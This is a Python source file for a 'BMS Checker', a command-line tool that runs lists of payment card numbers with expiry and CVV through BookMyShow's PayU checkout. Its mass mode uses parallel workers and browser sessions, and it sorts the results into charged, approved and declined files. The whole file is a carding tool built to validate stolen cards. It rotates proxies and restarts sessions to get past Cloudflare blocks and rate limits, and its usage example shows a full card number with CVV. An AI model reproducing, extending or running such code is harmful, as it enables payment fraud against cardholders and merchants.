"""
bms_checker.py — BMS (BookMyShow + PayU) Single + Mass Checker.  v2.

Mass mode uses a pool of persistent BmsSessions (one browser per worker),
warmed once, then reused per CC.  Roughly 35s/CC vs 75s in v1.

  single : one CC, run_bms_check (75s is fine for one)
  mass   : N BmsSession workers, warm once, ~35s/CC each

Usage:
    python3 bms_checker.py single "5178058277710722|11|26|087" -p proxies.txt
    python3 bms_checker.py mass -f ccs.txt -p proxies.txt -w 4
"""
from __future__ import annotations

import argparse
import asyncio
import json
import re
import sys
import time
from dataclasses import dataclass, field
from datetime import datetime
from pathlib import Path
from typing import Optional

from payu3 import (
    run_bms_check, BmsResult, ProxyError, CloudflareBlocked,
    preflight, _norm_proxy,
)
from bms_session import BmsSession, Warm

# ── buckets ──────────────────────────────────────────────────────────────
_DECLINE_CODES = {
    "INSUFFICIENT_FUNDS", "DECLINED", "INCORRECT_CVV", "EXPIRED_CARD",
    "STOLEN_CARD", "INVALID_CARD", "NOT_ACCEPTED", "REFUSED_BY_ISSUER",
}
_APPROVE_CODES = {"3DS_REQUIRED", "CHALLENGE_REQUIRED", "APPROVED"}


def _bucket(code: str) -> str:
    c = (code or "ERROR").upper()
    if c == "CHARGED":
        return "CHARGED"
    if c in _APPROVE_CODES:
        return "APPROVED"
    if c in _DECLINE_CODES:
        return "DECLINED"
    return "ERROR"


# ── ANSI ─────────────────────────────────────────────────────────────────
_TTY = sys.stdout.isatty()


def _c(s, code):
    return f"\033[{code}m{s}\033[0m" if _TTY else s


DIM = lambda s: _c(s, "2")
BOLD = lambda s: _c(s, "1")
RED = lambda s: _c(s, "91")
GREEN = lambda s: _c(s, "92")
YELLOW = lambda s: _c(s, "93")
CYAN = lambda s: _c(s, "96")
MAGENTA = lambda s: _c(s, "95")


# ── proxy pool ───────────────────────────────────────────────────────────
class ProxyPool:
    def __init__(self, proxies: list[str], fail_limit: int = 3):
        self._raw = [_norm_proxy(p) for p in proxies if p and p.strip()]
        self._fail: dict[str, int] = {}
        self._lock = asyncio.Lock()
        self._rr = 0
        self.fail_limit = fail_limit
        self.bandwidth = 0
        self.auth = 0

    def __len__(self) -> int:
        return len(self._raw)

    def _alive(self):
        return [p for p in self._raw if self._fail.get(p, 0) < self.fail_limit]

    async def next(self) -> str:
        async with self._lock:
            alive = self._alive()
            if not alive:
                self._fail.clear()
                alive = self._raw
            if not alive:
                return ""
            p = alive[self._rr % len(alive)]
            self._rr += 1
            return p

    async def mark(self, proxy: str, reason: str) -> None:
        async with self._lock:
            if not proxy:
                return
            if reason in ("", "direct"):
                self._fail[proxy] = 0
                return
            if reason == "bandwidth":
                self.bandwidth += 1
            elif reason == "auth":
                self.auth += 1
            self._fail[proxy] = self._fail.get(proxy, 0) + 1

    def summary(self) -> dict:
        alive = len(self._alive())
        return {"total": len(self._raw), "alive": alive,
                "dead": len(self._raw) - alive,
                "bandwidth_hits": self.bandwidth, "auth_hits": self.auth}


# ── stats ────────────────────────────────────────────────────────────────
@dataclass
class Stats:
    total: int = 0
    done: int = 0
    charged: int = 0
    approved: int = 0
    declined: int = 0
    errored: int = 0
    started_at: float = field(default_factory=time.time)
    results: list[dict] = field(default_factory=list)

    def elapsed(self) -> float:
        return time.time() - self.started_at

    def cpm(self) -> float:
        e = self.elapsed()
        return (self.done / e * 60) if e > 0 else 0.0

    def eta(self) -> float:
        if self.done == 0:
            return 0.0
        rate = self.done / self.elapsed()
        return (self.total - self.done) / rate if rate > 0 else 0.0

    def tick(self, r: dict) -> None:
        self.done += 1
        b = r["response"]
        if b == "CHARGED":
            self.charged += 1
        elif b == "APPROVED":
            self.approved += 1
        elif b == "DECLINED":
            self.declined += 1
        else:
            self.errored += 1
        self.results.append(r)


# ── output ───────────────────────────────────────────────────────────────
class OutputManager:
    def __init__(self, outdir: Path):
        self.dir = outdir
        self.dir.mkdir(parents=True, exist_ok=True)
        ts = datetime.now().strftime("%Y%m%d_%H%M%S")
        self._files = {b: self.dir / f"{b.lower()}_{ts}.txt"
                       for b in ("CHARGED", "APPROVED", "DECLINED", "ERROR")}
        self.json_out = self.dir / f"results_{ts}.json"
        self._fh = {b: open(p, "a", encoding="utf-8", buffering=1)
                    for b, p in self._files.items()}
        self._buf = []

    def write(self, r: dict) -> None:
        try:
            self._fh[r["response"]].write(
                f"{r['cc']}|{r['response_code']}|{r['real_response']}|{r['amount']}\n"
            )
        except Exception:
            pass
        self._buf.append(r)

    def flush(self) -> None:
        try:
            with open(self.json_out, "w", encoding="utf-8") as f:
                json.dump(self._buf, f, indent=2)
        except Exception:
            pass

    def close(self) -> None:
        for fh in self._fh.values():
            try:
                fh.close()
            except Exception:
                pass
        self.flush()

    def paths(self) -> dict:
        return {**{b: str(p) for b, p in self._files.items()}, "json": str(self.json_out)}


# ── sanitize ─────────────────────────────────────────────────────────────
def _sanitize(res: BmsResult, cc: str) -> dict:
    code = res.response_code or "ERROR"
    return {
        "cc": cc, "response_code": code, "response": _bucket(code),
        "real_response": res.real_response or "N/A",
        "amount": res.amount or "0.00", "currency": "INR", "gateway": "BMS",
        "transaction_id": res.transaction_id, "booking_id": res.booking_id,
        "payment_id": res.payment_id,
    }


def _err(cc: str, code: str, detail: str = "") -> dict:
    return {
        "cc": cc, "response_code": code, "response": _bucket(code),
        "real_response": detail or "ERROR", "amount": "0.00", "currency": "INR",
        "gateway": "BMS", "transaction_id": "", "booking_id": "", "payment_id": "",
    }


# ── single mode (unchanged flow — 75s is fine for one) ──────────────────
async def _check_single(cc, proxy, retries=2, retry_delay=2.0) -> dict:
    last = ""
    for attempt in range(retries + 1):
        try:
            res = await run_bms_check(cc, proxy)
            return _sanitize(res, cc)
        except ProxyError as e:
            last = f"proxy {e.reason}"
            if attempt < retries:
                await asyncio.sleep(retry_delay)
                continue
            return _err(cc, "PROXY_ERROR", last)
        except CloudflareBlocked as e:
            last = f"cf: {str(e)[:80]}"
            if attempt < retries:
                await asyncio.sleep(retry_delay + 1)
                continue
            return _err(cc, "CLOUDFLARE_BLOCKED", last)
        except Exception as e:
            last = str(e)[:160] or "unknown"
            if attempt < retries:
                await asyncio.sleep(retry_delay)
                continue
            low = last.lower()
            if "invalid card format" in low:
                return _err(cc, "INVALID_CARD", last)
            if any(k in low for k in ("proxy", "connect", "tunnel", "timeout")):
                return _err(cc, "PROXY_ERROR", last)
            return _err(cc, "ERROR", last)
    return _err(cc, "ERROR", last or "retries exhausted")


async def _run_single(args) -> int:
    proxies = _load_proxies(Path(args.proxies)) if args.proxies else []
    pool = ProxyPool(proxies) if proxies else ProxyPool([])

    cc = args.cc or input(CYAN("  cc (num|mm|yy|yyy|cvv): ")).strip()
    norm = _normalize_cc(cc)
    if not norm:
        print(RED("  invalid cc format"))
        return 2

    proxy = await pool.next() if len(pool) else ""
    if proxy:
        reason = preflight(proxy)
        if reason not in ("", "direct"):
            print(YELLOW(f"  [proxy] first proxy: {reason}"))
            await pool.mark(proxy, reason)

    print(f"\n  {BOLD('checking')} {norm}\n")
    t0 = time.time()
    result = await _check_single(norm, proxy, args.retries, args.retry_delay)
    dt = time.time() - t0
    tag = {"CHARGED": GREEN("CHARGED"), "APPROVED": CYAN("APPROVED"),
           "DECLINED": RED("DECLINED"), "ERROR": YELLOW("ERROR")}[result["response"]]
    print(f"  {tag}  {BOLD(result['response_code'])}  ₹{result['amount']}  "
          f"{DIM(f'({dt:.1f}s)')}")
    print(f"  {DIM('real:')} {result['real_response']}")
    return 0


# ── mass mode (session pool per worker) ─────────────────────────────────
async def _run_mass(args) -> int:
    ccs = _load_ccs(Path(args.file))
    if not ccs:
        print(RED("  no valid CCs"))
        return 2

    proxies = _load_proxies(Path(args.proxies)) if args.proxies else []
    pool = ProxyPool(proxies, fail_limit=args.proxy_fail_limit) if proxies else ProxyPool([])

    workers = max(1, args.workers)
    if not proxies and workers > 1:
        print(YELLOW("  [warn] no proxies at multi-worker — CF rate limit likely"))
    if proxies and workers > len(proxies):
        workers = max(1, len(proxies))
        print(YELLOW(f"  [warn] workers capped to {workers} (= proxies)"))

    outdir = Path(args.outdir)
    outs = OutputManager(outdir)
    stats = Stats(total=len(ccs))

    queue: asyncio.Queue = asyncio.Queue()
    for cc in ccs:
        queue.put_nowait(cc)
    print_lock = asyncio.Lock()
    idx_counter = {"n": 0}
    stop = asyncio.Event()

    print()
    print(f"  file     : {args.file}  ({len(ccs)} cc)")
    print(f"  proxies  : {len(proxies)}" + ("" if proxies else "  (direct)"))
    print(f"  workers  : {workers}")
    print(f"  outdir   : {outdir.resolve()}")
    print(f"  timeout  : pay={args.pay_timeout}s  warm=90s")
    print()

    async def _emit(result: dict) -> None:
        async with print_lock:
            idx_counter["n"] += 1
            stats.tick(result)
            outs.write(result)
            print(_fmt_result(idx_counter["n"], len(ccs), result))
            if not args.quiet and (stats.done % args.stats_every == 0):
                print(_fmt_stats(stats))

    async def _worker(wid: int):
        proxy = await pool.next() if len(pool) else ""
        session = None
        warm = None
        try:
            session = BmsSession(proxy)
            await session.start(timeout=90)
            try:
                warm = await session.warm()
            except CloudflareBlocked:
                await pool.mark(proxy, "cf")
                raise
            except Exception as e:
                # warmup failed — report and exit this worker (its queue items go to others)
                await _emit(_err("(worker)", "ERROR", f"warmup: {str(e)[:100]}"))
                return

            while not stop.is_set():
                try:
                    cc = queue.get_nowait()
                except asyncio.QueueEmpty:
                    return
                if not cc:
                    continue
                # per-CC attempt with retry-on-CF/session restart
                result = None
                for attempt in range(2):
                    try:
                        res = await session.check(cc, warm, pay_timeout=args.pay_timeout)
                        result = _sanitize(res, cc)
                        break
                    except CloudflareBlocked:
                        # restart session with a new proxy
                        try:
                            await session.close()
                        except Exception:
                            pass
                        proxy = await pool.next() if len(pool) else ""
                        session = BmsSession(proxy)
                        await session.start(timeout=90)
                        try:
                            warm = await session.warm()
                        except Exception as e:
                            result = _err(cc, "ERROR", f"rewarm: {str(e)[:100]}")
                            break
                        continue
                    except ProxyError as e:
                        await pool.mark(proxy, e.reason)
                        if attempt == 0:
                            try:
                                await session.close()
                            except Exception:
                                pass
                            proxy = await pool.next() if len(pool) else ""
                            session = BmsSession(proxy)
                            try:
                                await session.start(timeout=90)
                                warm = await session.warm()
                            except Exception as e:
                                result = _err(cc, "PROXY_ERROR", str(e)[:100])
                                break
                            continue
                        result = _err(cc, "PROXY_ERROR", e.reason)
                        break
                    except Exception as e:
                        result = _err(cc, "ERROR", str(e)[:160])
                        break
                if result is None:
                    result = _err(cc, "ERROR", "retry exhausted")
                await _emit(result)
        finally:
            if session:
                try:
                    await session.close()
                except Exception:
                    pass

    tasks = [asyncio.create_task(_worker(i)) for i in range(workers)]

    try:
        await asyncio.gather(*tasks)
    except KeyboardInterrupt:
        print()
        print(YELLOW("  [interrupt] flushing partial results…"))
        stop.set()
        for t in tasks:
            t.cancel()
        try:
            await asyncio.gather(*tasks, return_exceptions=True)
        except Exception:
            pass
    finally:
        outs.close()
        print()
        print(_fmt_stats(stats))
        _print_summary(stats, outs, pool)

    return 0


# ── renderers ────────────────────────────────────────────────────────────
def _fmt_result(idx: int, total: int, r: dict) -> str:
    tag = {"CHARGED": GREEN("CHARGED"), "APPROVED": CYAN("APPROVED"),
           "DECLINED": RED("DECLINED"), "ERROR": YELLOW("ERROR")}[r["response"]]
    short = r["cc"][:6] + "…" + r["cc"][-4:] if len(r["cc"]) > 12 else r["cc"]
    return (f"[{idx:>4}/{total}] {tag:<14} {short:<16} "
            f"{r['response_code']:<18} ₹{r['amount']:<10} {DIM(r['real_response'][:40])}")


def _fmt_stats(s: Stats) -> str:
    frac = (s.done / s.total) if s.total else 0
    fw = int(28 * frac)
    bar = "█" * fw + "░" * (28 - fw)
    return (f"{BOLD('stats')} [{bar}] {s.done}/{s.total} ({frac*100:5.1f}%)  "
            f"{GREEN(f'C={s.charged}')} {CYAN(f'A={s.approved}')} "
            f"{RED(f'D={s.declined}')} {YELLOW(f'E={s.errored}')}  "
            f"{DIM(f'{s.cpm():.1f}/min eta={int(s.eta())}s')}")


def _print_banner() -> None:
    print(MAGENTA("═" * 72))
    print(MAGENTA("  BMS Checker — BookMyShow · PayU/Juspay · single + mass  v2"))
    print(MAGENTA("═" * 72))


def _print_summary(s: Stats, outs: OutputManager, pool: ProxyPool) -> None:
    print(BOLD(MAGENTA("═" * 72)))
    print(BOLD(MAGENTA("  SUMMARY")))
    print(MAGENTA("═" * 72))
    print(f"  total   : {s.total}  in {s.elapsed():.1f}s ({s.cpm():.1f}/min)")
    print(f"  {GREEN('CHARGED')}  : {s.charged}")
    print(f"  {CYAN('APPROVED')} : {s.approved}")
    print(f"  {RED('DECLINED')} : {s.declined}")
    print(f"  {YELLOW('ERROR')}    : {s.errored}")
    if len(pool):
        ps = pool.summary()
        print(f"  proxies  : {ps['alive']}/{ps['total']} alive "
              f"(bw={ps['bandwidth_hits']} auth={ps['auth_hits']})")
    print(f"\n  {BOLD('outputs')}:")
    for name, path in outs.paths().items():
        print(f"    {name:<10} → {path}")
    print(MAGENTA("═" * 72))


# ── loaders ──────────────────────────────────────────────────────────────
_CC_RE = re.compile(r"^(\d{13,19})[|/\s]+(\d{1,2})[|/\s]+(\d{2,4})[|/\s]+(\d{3,4})$")


def _normalize_cc(line: str) -> Optional[str]:
    line = line.strip()
    if not line or line.startswith("#"):
        return None
    m = _CC_RE.match(line)
    if not m:
        return None
    num, mo, yr, cvv = m.groups()
    if len(yr) == 2:
        yr = "20" + yr
    return f"{num}|{mo.zfill(2)}|{yr}|{cvv}"


def _load_ccs(path: Path) -> list[str]:
    out, bad = [], 0
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        for raw in f:
            cc = _normalize_cc(raw)
            if cc:
                out.append(cc)
            elif raw.strip() and not raw.strip().startswith("#"):
                bad += 1
    if bad:
        print(YELLOW(f"  [load] skipped {bad} malformed line(s)"))
    return out


def _load_proxies(path: Optional[Path]) -> list[str]:
    if not path or not path.exists():
        return []
    out = []
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        for raw in f:
            line = raw.strip()
            if line and not line.startswith("#"):
                out.append(line)
    return out


# ── CLI ──────────────────────────────────────────────────────────────────
def _build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(prog="bms_checker",
                                description="BMS Single + Mass Checker v2")
    sub = p.add_subparsers(dest="mode", required=True)

    def _common(sp):
        sp.add_argument("--retries", type=int, default=2)
        sp.add_argument("--retry-delay", dest="retry_delay", type=float, default=2.0)

    sp = sub.add_parser("single")
    sp.add_argument("cc", nargs="?")
    sp.add_argument("-p", "--proxies")
    _common(sp)

    mp = sub.add_parser("mass")
    mp.add_argument("-f", "--file", required=True)
    mp.add_argument("-p", "--proxies")
    mp.add_argument("-w", "--workers", type=int, default=2)
    mp.add_argument("--outdir", default="bms_out")
    mp.add_argument("--stats-every", dest="stats_every", type=int, default=10)
    mp.add_argument("--proxy-fail-limit", dest="proxy_fail_limit", type=int, default=3)
    mp.add_argument("--pay-timeout", dest="pay_timeout", type=int, default=45,
                    help="seconds to wait for Pay button / checkoutx (default 45)")
    mp.add_argument("-q", "--quiet", action="store_true")
    _common(mp)
    return p


async def _amain(args) -> int:
    if args.mode == "single":
        return await _run_single(args)
    if args.mode == "mass":
        return await _run_mass(args)
    return 2


def main() -> int:
    _print_banner()
    args = _build_parser().parse_args()
    try:
        return asyncio.run(_amain(args))
    except KeyboardInterrupt:
        print(YELLOW("\n  [exit] interrupted"))
        return 130


if __name__ == "__main__":
    raise SystemExit(main())